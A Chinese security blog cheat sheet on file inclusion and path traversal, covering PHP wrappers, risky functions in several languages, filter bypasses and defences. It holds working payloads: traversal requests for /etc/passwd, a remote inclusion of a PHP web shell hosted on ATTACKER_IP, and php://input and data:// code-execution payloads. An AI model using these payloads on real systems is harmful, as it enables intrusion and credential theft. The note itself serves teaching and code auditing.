---
title: "文件包含与路径遍历：一份跨语言高危函数速查表"
description: "把 LFI、RFI、路径遍历和 PHP 伪协议整理成一张表，附多语言高危函数清单与实战利用链"
author: 薛易灿
date: 2026-03-26
tags: [lfi, rfi, 文件包含, php, 路径遍历]
category: Web
type: note
draft: false
difficulty: medium
featured: true
status: published
---

## 一句话原理

**用户可控的路径 + 加载或读取文件 = 漏洞。**

这句话可以套用到几乎所有语言。区别只在于「加载」这个动作会不会顺带执行代码：

| 行为 | 漏洞类型 | 危害 |
|------|----------|------|
| `include` / `require` | 文件包含 LFI / RFI | 可执行代码，直接 RCE |
| `open` / `readFile` / `readfile` | 路径遍历 | 读任意文件，泄露源码与凭据 |
| 加载模板 / 加载类 | 注入 / 包含 | 执行代码 |

所以审代码时不用背函数，只要顺着「用户输入 → 拼进路径 → 交给文件函数」这条线找，就能定位绝大多数案例。

## 一、三种危害等级

### 1. 路径遍历（Path Traversal）

只读不执行。目标是跳出 Web 根目录，读 `../../../../etc/passwd`、`/proc/self/environ`、应用配置文件、SSH 私钥。

```text
GET /download?file=../../../../etc/passwd HTTP/1.1
```

判断是否成功很简单：Linux 看 `root:x:0:0`，Windows 看 `[extensions]` 或 `[fonts]`。

### 2. 本地文件包含（LFI）

PHP 的 `include()` 会把**任何文件**当成 PHP 代码解析，只要文件里出现 `<?php ... ?>` 就执行。所以 LFI 的危害不只是「读」，而是「读到一个能被我写入内容的文件，就能升级成 RCE」。

常见的升级路径：

- **日志投毒**：把 payload 写进 `User-Agent`，再包含 `/var/log/apache2/access.log`
- **`/proc/self/environ`**：把 payload 塞进 `User-Agent` 之外的环境变量
- **会话文件**：`/tmp/sess_<PHPSESSID>`，把 payload 存进 session
- **文件上传 + 包含**：先传一张带 PHP 代码的图片，再包含它

### 3. 远程文件包含（RFI）

`allow_url_include = On` 时，`include($_GET['page'])` 可以直接包含 `http://attacker.com/shell.txt`。

这是最省事的一种：在自己机器上起一个 HTTP 服务托管木马，目标一包含就执行。

```bash
# 攻击机：托管 shell.txt，内容为 <?php system($_GET['cmd']); ?>
python3 -m http.server 8000
```

```text
http://target/index.php?page=http://ATTACKER_IP:8000/shell.txt&cmd=id
```

> 现实里 `allow_url_include` 默认关闭，所以 RFI 比 LFI 少见。但只要目标开了，它就是一步到位的 RCE。

## 二、PHP 伪协议：LFI 的核心武器

LFI 只有配上伪协议才真正好用。常用的四个：

| 协议 | 用途 | 典型 payload |
|------|------|--------------|
| `php://filter` | 读源码（base64 编码避免被当 PHP 执行） | `php://filter/convert.base64-encode/resource=index.php` |
| `php://input` | 把 POST body 当 PHP 代码执行 | `?file=php://input` + POST `<?php system('id');?>` |
| `data://` | 内联 payload，需要 `allow_url_include=On` | `data://text/plain;base64,PD9waHAgc3lzdGVtKCdpZCcpOz8+` |
| `phar://` | 反序列化入口，可配合上传的 phar 文件 | `phar://upload/avatar.jpg/x` |

`php://filter` 是**读源码**的万能钥匙。直接包含 `index.php` 只会执行它、看不到代码，套上 base64 过滤器才能把源码当成字符串读出来：

```text
?file=php://filter/convert.base64-encode/resource=config.php
```

拿到 base64 后本地解码即可。注意 `resource=` 后面不能带 `../` 之外的过滤器，链式写法是 `php://filter/read=convert.base64-encode/resource=...`。

## 三、多语言高危函数速查表

### PHP

```php
// 执行代码型（可 RCE）
include()  include_once()  require()  require_once()

// 读取文件型（路径遍历）
file_get_contents()  fopen()  readfile()  file()  copy()

// 协议型（高危）
php://filter  php://input  data://  phar://  zip://
```

### Java

```java
// 文件读取 / 路径穿越
FileInputStream  FileReader  Files.readAllBytes()  getResourceAsStream()

// 页面包含 / 转发（路径可控时可读任意 JSP）
request.getRequestDispatcher(path).forward(request, response)

// 类加载（RFI 的 Java 版本）
Class.forName()  URLClassLoader
```

### Python

```python
# 文件读取 / 路径遍历
open()  os.popen()  subprocess 拼接路径

# 模板与动态导入（可执行代码）
__import__()  exec(open(...).read())  jinja2 render（模板路径可控 = SSTI）
```

### JavaScript / Node.js

```javascript
// 文件读取
fs.readFile()  fs.readFileSync()  fs.open()

// 模块加载（RCE）
require()  import()
```

### C# / .NET

```csharp
File.ReadAllText()  File.OpenRead()  Assembly.LoadFrom()
```

### Go

```go
os.ReadFile()  os.Open()  ioutil.ReadFile()
```

## 四、绕过过滤的常见手法

WAF 和代码里的 `str_replace('../', '')` 都只做一次替换，所以：

| 手法 | 输入 | 说明 |
|------|------|------|
| 递归绕过 | `....//` | 替换一次后剩 `../` |
| URL 编码 | `..%2f` | 服务端解码后变成 `../` |
| 双重编码 | `..%252f` | 解码两次的场景 |
| 绝对路径 | `/etc/passwd` | 直接跳过相对路径检查 |
| 空字节截断 | `../../etc/passwd%00.png` | 仅 PHP < 5.3.4 |
| 路径长度截断 | 大量 `./` 填充 | 老版本 Windows |

空字节截断的代码长这样，`%00` 之后的内容会被 C 层字符串截掉，扩展名检查形同虚设：

```php
include($_GET['page'] . ".php");   // ?page=../../etc/passwd%00
```

## 五、防御要点

1. **不要用用户输入拼路径**。用白名单 ID → 文件名的映射表，请求只传 ID。
2. **`realpath()` 后校验前缀**，确认解析结果仍在允许目录内。
3. **关掉不必要的开关**：`allow_url_include = Off`、`allow_url_fopen = Off`。
4. **最小权限**：Web 进程不要有读 `/etc/shadow`、`~/.ssh` 的权限。
5. **日志与配置目录移出 Web 根**，避免「上传即包含」。

```php
// 相对安全的写法：白名单 + 前缀校验
$allow = ['about' => 'pages/about.php', 'help' => 'pages/help.php'];
$key = $_GET['page'] ?? '';
if (!isset($allow[$key])) { http_response_code(404); exit; }
include __DIR__ . '/' . $allow[$key];
```

## 小结

文件包含这类漏洞的可怕之处在于**它不需要你写文件**：只要能控制一个已存在文件的内容（日志、session、上传的图片），就能把「读文件」变成「执行代码」。审代码时优先找 `include` 后面那个变量，比找 SQL 拼接收益更高。
